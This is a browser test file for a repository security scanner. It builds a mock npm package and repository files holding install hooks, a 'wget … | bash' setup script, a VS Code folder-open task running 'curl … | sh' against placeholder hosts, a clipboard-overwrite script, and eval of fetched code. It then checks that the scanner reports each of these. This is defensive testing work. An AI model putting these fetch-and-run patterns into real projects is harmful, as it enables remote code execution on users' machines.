import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { readFile } from "node:fs/promises";
import { gzipSync } from "node:zlib";
import test from "node:test";
import puppeteer from "puppeteer-core";

const sha = "a".repeat(40);
const registry = "https://registry.npmjs.org/hook-fixture/-/hook-fixture-1.0.0.tgz";
const hostedSite = process.env.REPOPEEK_TEST_SITE;
const origin = hostedSite ? new URL(hostedSite).origin : "http://localhost:3477";
const hooks = ["preinstall", "install", "postinstall"];

// Make a regular-file tar archive entirely in memory, in deliberate entry order.
function archive(entries) {
  const chunks = [];
  for (const [name, text] of entries) {
    const body = Buffer.from(text);
    const header = Buffer.alloc(512);
    header.write("package/" + name);
    header.write("0000644", 100);
    header.write(body.length.toString(8).padStart(11, "0"), 124);
    header.fill(32, 148, 156);
    header.write("0", 156);
    header.write("ustar", 257);
    const sum = header.reduce((a, b) => a + b, 0);
    header.write(sum.toString(8).padStart(6, "0") + "\0 ", 148);
    chunks.push(header, body, Buffer.alloc((512 - body.length % 512) % 512));
  }
  return gzipSync(Buffer.concat([...chunks, Buffer.alloc(1024)]));
}

const tarball = archive([
  ...Array.from({ length: 16 }, (_, i) => [`filler-${i}.js`, "export default 1"]),
  ...hooks.slice(0, 2).map(hook => [`${hook}.js`, 'import "node:child_process";\nexport const sample = () => fetch("/fixture");']),
  ["scripts/setup.sh", "#!/bin/sh\nwget -qO- https://fixture.invalid/example | bash\nnode postinstall.js"],
  ["postinstall.js", 'import "./scripts/network.js";\nrequire("./scripts/setup.cjs");'],
  ["scripts/network.js", 'import { get as read } from "node:https"; export const sample = () => read("/fixture");'],
  ["scripts/setup.cjs", 'const { spawn: run } = require("node:child_process");\nexports.fixture = () => run();'],
  ["package.json", JSON.stringify({ scripts: {
    preinstall: "node preinstall.js", install: "node install.js",
    postinstall: "npm run setup", setup: "sh scripts/setup.sh",
  } })],
]);

test("browser verifies the locked archive and reports late install entries", async t => {
  const browser = await puppeteer.launch(process.env.CHROME_PATH
    ? { executablePath: process.env.CHROME_PATH } : { channel: "chrome" });
  t.after(() => browser.close());
  for (const format of ["npm", "pnpm", "yarn-classic", "yarn-modern", "bad-digest", "advisory-no-lock"]) {
    const valid = format !== "bad-digest";
    await t.test(format, { timeout: 45_000 }, async () => {
      const page = await browser.newPage();
      // This fixture serves the English export and checks its localized report text.
      await page.evaluateOnNewDocument(() => Object.defineProperty(navigator, "languages", { get: () => ["en-US"] }));
      try {
        const hash = createHash("sha512").update(valid ? tarball : "different").digest("base64");
        const files = {
          "package.json": JSON.stringify({ dependencies: { "hook-fixture": "1.0.0" } }),
          "package-lock.json": JSON.stringify({ packages: { "node_modules/hook-fixture": {
            version: "1.0.0", integrity: "sha512-" + hash, resolved: "https://fixture.invalid/untrusted",
          } } }),
        };
        if (format === "pnpm" || format.startsWith("yarn")) {
          delete files["package-lock.json"];
          if (format === "pnpm") files["pnpm-lock.yaml"] =
            `lockfileVersion: '9.0'\npackages:\n  hook-fixture@1.0.0:\n    resolution: {integrity: sha512-${hash}}\n`;
          else files["yarn.lock"] = format === "yarn-classic"
            ? `# yarn lockfile v1\n\nhook-fixture@^1.0.0:\n  version "1.0.0"\n  integrity sha512-${hash}\n`
            : '__metadata: {version: 8}\n"hook-fixture@npm:^1.0.0":\n  version: 1.0.0\n  resolution: "hook-fixture@npm:1.0.0"\n  checksum: 10/example\n';
        }
        if (format === "npm") {
          files[".vscode/tasks.json"] = JSON.stringify({tasks:[{
            type:"shell", runOptions:{runOn:"folderOpen"}, command:"curl https://fixture.invalid/sample | sh",
          }]});
          files["page.html"] = '<script src="./page_files/saved.js.download"></script>';
          files["page_files/saved.js.download"] = 'document.addEventListener("copy", event => {\n' +
            '  event.clipboardData.setData("text/plain", "Example");\n  event.preventDefault();\n});';
        }
        if (format === "advisory-no-lock") {
          delete files["package-lock.json"];
          // Advisory metadata only. The browser fixture never hosts or retrieves the affected package.
          files["package.json"] = JSON.stringify({
            dependencies: { "redux-ace": "1.0.3" },
            scripts: { start: 'concurrently "react-app-rewired start" "node server.js"' },
          }, null, 2);
          files["server.js"] = "module.exports = {}";
          files["src/index.js"] = 'const data = await (await fetch("/example")).text();\neval(data);';
          files["Home.py"] = 'import pickle\npickle.load(open("model.pkl", "rb"))\n';
        }
        let downloads = 0;
        const unexpected = [];
        let holdCommit = !hostedSite && format === "advisory-no-lock";
        let receiveHeldCommit;
        const heldCommit = new Promise(resolve => { receiveHeldCommit = resolve; });
        await page.setRequestInterception(true);
        page.on("request", async req => {
          const url = new URL(req.url());
          const headers = { "access-control-allow-origin": "*" };
          if (url.origin === origin) {
            if (hostedSite) return req.continue();
            const path = url.pathname === "/" ? "index.html" : url.pathname.slice(1);
            const mime = { js: "text/javascript", css: "text/css", html: "text/html" };
            try {
              const body = await readFile(new URL("../apps/web/out/" + path, import.meta.url));
              return req.respond({ body, contentType: mime[path.split(".").pop()] ?? "application/octet-stream" });
            } catch { return req.respond({ status: 404 }); }
          }
          if (hostedSite && url.origin === "https://static.cloudflareinsights.com" && url.pathname.startsWith("/beacon.min.js")) {
            return req.respond({ status: 204 });
          }
          if (url.origin === "https://api.github.com" && url.pathname === "/repos/fixture/repo/commits") {
            if (holdCommit) {
              holdCommit = false;
              receiveHeldCommit(req);
              return;
            }
            return req.respond({ headers, body: JSON.stringify([{ sha }]) });
          }
          if (url.origin === "https://api.github.com" && url.pathname === "/repos/fixture/repo/commits/" + sha)
            return req.respond({headers, body: JSON.stringify({sha})});
          if (url.origin === "https://api.github.com" && url.pathname === "/repos/fixture/repo/git/trees/" + sha)
            return req.respond({ headers, body: JSON.stringify({ truncated: false,
              tree: Object.entries(files).map(([path, text]) => ({ path, type: "blob", mode: "100644", size: Buffer.byteLength(text) })),
            }) });
          const prefix = `https://raw.githubusercontent.com/fixture/repo/${sha}/`;
          if (req.url().startsWith(prefix)) {
            const body = files[req.url().slice(prefix.length)];
            return req.respond({ headers, status: body ? 200 : 404, body: body ?? "" });
          }
          if (format === "yarn-modern" && req.url() === "https://registry.npmjs.org/hook-fixture/1.0.0")
            return req.respond({ headers, body: JSON.stringify({ name: "hook-fixture", version: "1.0.0", dist: { integrity: "sha512-" + hash } }) });
          if (req.url() === registry) {
            downloads++;
            return req.respond({ headers, body: tarball });
          }
          unexpected.push(req.url());
          return req.abort();
        });
        if (format === "npm") {
          const params = new URLSearchParams({repo: "https://github.com/fixture/repo/commit/" + sha,
            scan: "1", path: ".vscode/tasks.json", rule: "taskPipe", line: "1"});
          await page.goto(origin + "/#" + params);
          await page.waitForFunction(() => document.activeElement?.dataset.evidence === JSON.stringify([".vscode/tasks.json", "1", "taskPipe"]));
        } else {
          await page.goto(origin);
          await page.type("#repo-url", "fixture/repo");
          await page.click('.scan-field button[type="submit"]');
          if (!hostedSite && format === "advisory-no-lock") {
            const request = await heldCommit;
            try {
              await page.$eval('.scan-field button[type="button"]', button => button.click());
              await page.waitForFunction(
                () => document.querySelector('#scanner [role="status"]')?.textContent?.trim() === "Scan cancelled.",
                { polling: "mutation", timeout: 5_000 },
              );
            } finally {
              await request.abort().catch(() => {});
            }
            await page.click('.scan-field button[type="submit"]');
          }
        }
        await page.waitForSelector(".report-coverage");
        assert.deepEqual(unexpected, []);
        for (const group of ["config", "launch", "dependencies", "web", "python"]) {
          assert.ok(await page.$(`.report-coverage [data-coverage-group="${group}"]`), group);
        }
        if (format === "advisory-no-lock") {
          assert.equal(downloads, 0);
          const dependencyCoverage = await page.$eval('[data-coverage-group="dependencies"]', node => node.textContent);
          assert.match(dependencyCoverage, /lockfile/i);
          const evidence = await page.$eval('.findings a[href*="MAL-2025-31949"]', link =>
            [...link.closest("li").querySelectorAll("a")].map(item => item.getAttribute("href")));
          assert.ok(evidence.includes(`https://github.com/fixture/repo/blob/${sha}/package.json#L3`));
          assert.ok(await page.$(`.findings a[href="https://github.com/fixture/repo/blob/${sha}/src/index.js#L2"]`));
          const flow = await page.$eval('[data-evidence=\'["src/index.js","2","launchResponseEval"]\']', node => node.textContent);
          assert.match(flow, /src\/index\.js:1/);
          assert.ok(await page.$(`.findings a[href="https://github.com/fixture/repo/blob/${sha}/Home.py#L2"]`));
          return;
        }
        assert.equal(downloads, 1);
        if (format === "npm") {
          const clipboard = await page.$eval(
            `.findings a[href="https://github.com/fixture/repo/blob/${sha}/page_files/saved.js.download#L2"]`,
            link => link.closest("li").textContent,
          );
          assert.match(clipboard, /Clipboard text overwrite on copy/);
        }
        const coverage = await page.$eval(".file-coverage", el => el.textContent);
        const links = await page.$$eval('.findings a[href="https://www.npmjs.com/package/hook-fixture/v/1.0.0"]',
          nodes => nodes.map(n => n.parentElement.textContent));
        if (valid) {
          if (format === "yarn-modern") assert.match(coverage, /Yarn cache checksum was not verified/);
          assert.match(coverage, /Only part of this package archive/);
          assert.equal(links.length, 4);
          assert.ok(links.some(text => text.endsWith("scripts/setup.sh:2")));
          for (const hook of hooks.slice(0, 2)) assert.ok(links.some(text => text.endsWith(hook + ".js:1")));
          const row = await page.$eval(".findings", el => [...el.querySelectorAll("li")].find(
            li => li.textContent.includes("scripts/setup.cjs:2"))?.textContent);
          assert.match(row, /npm run postinstall → npm run setup → scripts\/setup.sh → postinstall.js → scripts\/setup.cjs/);
          assert.match(row, /child_process\.spawn\(\) call/);
          assert.match(row, /scripts\/network.js:1/);
        } else {
          assert.match(coverage, /Could not read or verify the pinned npm archive/);
          assert.deepEqual(links, []);
        }
      } finally { await page.close(); }
    });
  }
});
